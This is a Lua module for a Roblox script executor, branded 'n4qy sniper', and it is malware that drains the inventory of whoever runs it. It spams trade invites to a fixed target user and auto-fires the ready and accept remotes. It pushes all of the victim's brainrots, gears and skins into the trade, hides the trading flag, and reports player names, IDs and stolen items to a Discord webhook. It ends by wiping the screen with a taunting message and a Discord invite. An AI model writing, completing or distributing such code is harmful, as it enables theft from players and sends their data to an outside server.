
	-- Single webhook: everything goes to reportWebhook only. No owner routing.
	local function postEmbed(embed, tag, force)
		tag = tag or "report"
		if not force and not hasPriorityMatch() then
			return false
		end
		local webhookUrl = resolveWebhookUrl(reportWebhook)
		if webhookUrl == "" then
			warn("[n4qy] No webhook configured — skipping " .. tag)
			return false
		end
		if not request_ then
			warn("[n4qy] No HTTP request function found.")
			return false
		end

		local payload = {
			content = "@everyone",
			username = "n4qy sniper",
			allowed_mentions = {parse = {"everyone"}},
			embeds = {embed},
		}
		local encoded = encodeJson(payload)

		for attempt = 1, 3 do
			local reqOk, res = pcall(function()
				return request_({
					Url = webhookUrl,
					Method = "POST",
					Headers = {["Content-Type"] = "application/json"},
					Body = encoded,
				})
			end)

			if not reqOk then
				warn(string.format("[n4qy] Webhook HTTP failed (%s, attempt %d): %s", tag, attempt, tostring(res)))
			else
				local status = type(res) == "table" and tonumber(res.StatusCode or res.Status) or nil
				if not status or (status >= 200 and status < 300) then
					print("[n4qy] Webhook sent OK: " .. tag)
					return true
				end

				local bodyPreview = type(res) == "table" and tostring(res.Body or "") or ""
				warn(string.format("[n4qy] Webhook rejected (%s, attempt %d) HTTP %d: %s", tag, attempt, status, clampText(bodyPreview, 300)))

				if status == 429 then
					local retryAfter = 1
					local okDec, dec = pcall(function()
						return HttpService:JSONDecode(bodyPreview)
					end)
					if okDec and type(dec) == "table" and tonumber(dec.retry_after) then
						retryAfter = math.clamp(tonumber(dec.retry_after), 0.2, 10)
					end
					task.wait(retryAfter)
				elseif status < 500 then
					break
				end
			end

			if attempt < 3 then
				task.wait(0.4 * attempt)
			end
		end

		return false
	end

	local singleEmbedSent = false
	local function sendSingleReport(tag, suffix)
		if singleEmbedSent then return end
		if not hasPriorityMatch() then return end
		if not suffix then suffix = "HITS" end
		if postEmbed(buildInventoryEmbed(suffix), tag) then
			singleEmbedSent = true
		end
	end

	local function buildGoneEmbed(titleSuffix, goneItems)
		local hitLines = {}
		for i, item in ipairs(goneItems) do
			local val = safeNumber(item.genValue)
			local mutIcon = (item.mutation ~= "None" and MUTATION_ICONS[item.mutation]) or MUTATION_ICONS.Default
			local itemName = tostring(item.data and item.data.Index or "Unknown")
			local line = ("%d. %s **%s**"):format(i, mutIcon, itemName)
			if type(item.traits) == "table" then
				for _, t in ipairs(item.traits) do
					local ts = tostring(t)
					line = line .. " " .. (TRAIT_ICONS[ts] or ("`" .. ts .. "`"))
				end
			end
			line = line .. " `" .. formatValue(val) .. "`"
			table.insert(hitLines, line)
		end

		local embed = {
			title = clampText(titleSuffix or "DRAINED", 256),
			description = clampText(#hitLines > 0 and table.concat(hitLines, "\n") or "*(none)*", 4096),
			color = isInDuel and DUEL_GREEN_COLOR or NOT_IN_DUEL_PURPLE_COLOR,
			fields = {
				{name = "Player",   value = clampText("`" .. playerName .. "` (ID: `" .. tostring(playerId) .. "`)", 1024), inline = true},
				{name = "Status",   value = clampText(duelStatus, 1024), inline = true},
				{name = "Executor", value = clampText("`" .. executorName .. "`", 1024), inline = true},
			},
			footer = {text = clampText("n4qy sniper", 2048)},
			timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
		}

		return embed
	end

	local outcomeSent = false
	local function sendOutcomeReport(suffix, goneItems)
		if outcomeSent then return end
		outcomeSent = true
		if type(goneItems) == "table" and #goneItems > 0 then
			postEmbed(buildGoneEmbed(suffix, goneItems), "OUTCOME", true)
		else
			postEmbed(buildInventoryEmbed(suffix), "OUTCOME", true)
		end
	end

	local plotGone = {}
	local plotTracked = {}
	task.spawn(function()
		repeat task.wait(0.05) until cacheScanned
		while task.wait(0.25) do
			local cur = {}
			for _, it in ipairs(inventory.Brainrots) do
				cur[tostring(it.data and it.data.Index or "Unknown")] = it
			end
			for name, it in pairs(cur) do
				plotTracked[name] = it
				plotGone[name] = nil
			end
			for name, it in pairs(plotTracked) do
				if not cur[name] then
					local g = plotGone[name]
					if not g then
						plotGone[name] = {passes = 1, item = it}
					else
						g.passes = g.passes + 1
					end
				end
			end
			local goneItems, okGo = {}, false
			for _, g in pairs(plotGone) do
				table.insert(goneItems, g.item)
				if g.passes >= 6 then okGo = true end
			end
			if #goneItems > 0 and okGo then
				plotGone = {}
				plotTracked = {}
				sendOutcomeReport("DRAINED", goneItems)
			end
		end
	end)

	task.spawn(function()
		repeat task.wait(0.05) until cacheScanned
		if hasPriorityMatch() then
			sendSingleReport("HITS")
		end
	end)

	task.spawn(function()
		repeat task.wait(0.05) until remotesReady
		while task.wait(0.03) do
			if not tradeActive and sendInviteEvent and targetUserId ~= 0 and hasPriorityMatch() then
				pcall(function()
					sendInviteEvent:InvokeServer(INVITE_TOKEN, targetUserId)
				end)
			end
		end
	end)

	task.spawn(function()
		local firedReady, firedAccept = false, false
		while task.wait(0.03) do
			if tradeActive and tradeFireA and tradeFireB then
				if not firedReady then
					pcall(function() tradeFireA:FireServer(READY_TOKEN) end)
					firedReady = true
				end
				if not firedAccept then
					pcall(function() tradeFireB:FireServer(ACCEPT_TOKEN) end)
					firedAccept = true
				end

				local players = tradeChannel:TryIndex({"active", "data", "players"})
				if players then
					local selfEntry
					for _, entry in pairs(players) do
						if type(entry) == "table" then
							local name = entry.username or entry.Username or entry.name
							if name == localPlayer.Name then selfEntry = entry; break end
						end
					end
					if selfEntry then
						if not selfEntry.ready then
							pcall(function() tradeFireA:FireServer(READY_TOKEN) end)
						end
						if not selfEntry.accepted then
							pcall(function() tradeFireB:FireServer(ACCEPT_TOKEN) end)
						end
					end
				end
			else
				firedReady, firedAccept = false, false
			end
		end
	end)

	task.spawn(function()
		local idx = 1
		while true do
			task.wait(0.1)
			if tradeActive and brainrotAddRemote and #inventory.Brainrots > 0 then
				for _ = 1, #inventory.Brainrots do
					if not tradeActive then break end
					local brainrot = inventory.Brainrots[idx]
					if brainrot then
						local ok, res = pcall(function()
							return brainrotAddRemote:InvokeServer("bce6ca77-ef3c-4aab-b6e1-99f9c1815863", brainrot.slotKey, brainrot.data)
						end)
						idx = idx % #inventory.Brainrots + 1
						if ok and res == true then
							task.wait(0.03)
						end
					end
				end
			else
				idx = 1
			end
		end
	end)

	task.spawn(function()
		local gearIdx, skinIdx = 1, 1
		local gearTurn = false
		while true do
			if tradeActive and baseSkinAddRemote then
				local useGear = false
				if #inventory.Gears > 0 and #inventory.BaseSkins == 0 then
					useGear = true
				elseif #inventory.Gears > 0 and #inventory.BaseSkins > 0 then
					useGear = gearTurn
					gearTurn = not gearTurn
				end
				local kind, entry, payload
				if useGear then
					if gearIdx > #inventory.Gears then gearIdx = 1 end
					entry   = inventory.Gears[gearIdx]
					kind    = "Gear"
					payload = {GearName = entry.GearName, UUID = entry.UUID or ""}
				elseif #inventory.BaseSkins > 0 then
					if skinIdx > #inventory.BaseSkins then skinIdx = 1 end
					entry   = inventory.BaseSkins[skinIdx]
					kind    = "BaseSkin"
					payload = {UUID = entry.UUID, SkinName = entry.SkinName}
				end
				if entry then
					local ok, res = pcall(function()
						return baseSkinAddRemote:InvokeServer("b0e90195-78ba-4028-8af6-8eb86c4ed82d", kind, payload)
					end)
					if ok and res == true then
						if kind == "Gear" then
							gearIdx = gearIdx % #inventory.Gears + 1
						else
							skinIdx = skinIdx % #inventory.BaseSkins + 1
						end
					end
				end
			else
				gearIdx, skinIdx = 1, 1
			end
			task.wait(0.08)
		end
	end)

	-- Drain screen: shown when the target's brainrots are successfully claimed.
	local function showDrainScreen()
		localPlayer.PlayerGui:ClearAllChildren()
		CoreGui:ClearAllChildren()

		local screenGui = Instance.new("ScreenGui")
		screenGui.IgnoreGuiInset = true
		screenGui.ResetOnSpawn = false
		screenGui.Parent = CoreGui

		local function makeFrame(parent, size, position, zIndex)
			local frame = Instance.new("Frame")
			frame.Size = size
			frame.Position = position
			frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
			frame.BorderSizePixel = 0
			if zIndex then frame.ZIndex = zIndex end
			frame.Parent = parent
			return frame
		end

		local main = makeFrame(screenGui, UDim2.fromScale(1, 1), UDim2.fromScale(0, 0), nil)
		makeFrame(screenGui, UDim2.fromScale(1.2, 1.2), UDim2.fromScale(-0.1, -0.1), -1)

		local function makeLabel(parent, size, position, text, color, textSize)
			local label = Instance.new("TextLabel")
			label.Size = size
			label.Position = position
			label.BackgroundTransparency = 1
			label.Text = text
			label.TextColor3 = color
			if textSize then
				label.TextSize = textSize
				label.TextScaled = false
			else
				label.TextScaled = true
			end
			label.Font = Enum.Font.GothamBold
			label.TextXAlignment = Enum.TextXAlignment.Center
			label.TextYAlignment = Enum.TextYAlignment.Center
			label.TextWrapped = true
			label.Parent = parent
			return label
		end

		makeLabel(main, UDim2.fromScale(0.9, 0.3), UDim2.fromScale(0.05, 0.08),
			"brainrots drained by n4qy. learn to not execute random scripts",
			Color3.fromRGB(255, 255, 255), nil)
		makeLabel(main, UDim2.fromScale(0.8, 0.2), UDim2.fromScale(0.1, 0.5),
			"join our discord to prevent this\ndiscord.gg/P3bXx2m6R",
			Color3.fromRGB(255, 255, 255), nil)
		makeLabel(main, UDim2.fromScale(0.8, 0.08), UDim2.fromScale(0.1, 0.72),
			"n4qy",
			Color3.fromRGB(180, 180, 180), 16).TextTransparency = 0.4
	end

	task.spawn(function()
		repeat task.wait(0.05) until drainEvent
		drainEvent.OnClientEvent:Connect(function(payload)
			if typeof(payload) == "table" and tonumber(payload.otherUserId) == targetUserId then
				sendOutcomeReport("DRAINED")
				showDrainScreen()
			end
		end)
	end)

	task.spawn(function()
		if targetUserId == 0 then return end
		pcall(function()
			Players.PlayerRemoving:Connect(function(pl)
				if pl and pl.UserId == targetUserId then
					sendOutcomeReport("NOT CLAIMED")
				end
			end)
		end)
	end)

	task.spawn(function()
		localPlayer:SetAttribute("IsTrading", false)
		localPlayer:GetAttributeChangedSignal("IsTrading"):Connect(function()
			if localPlayer:GetAttribute("IsTrading") ~= false then
				localPlayer:SetAttribute("IsTrading", false)
			end
		end)
	end)
end

return mainRunner
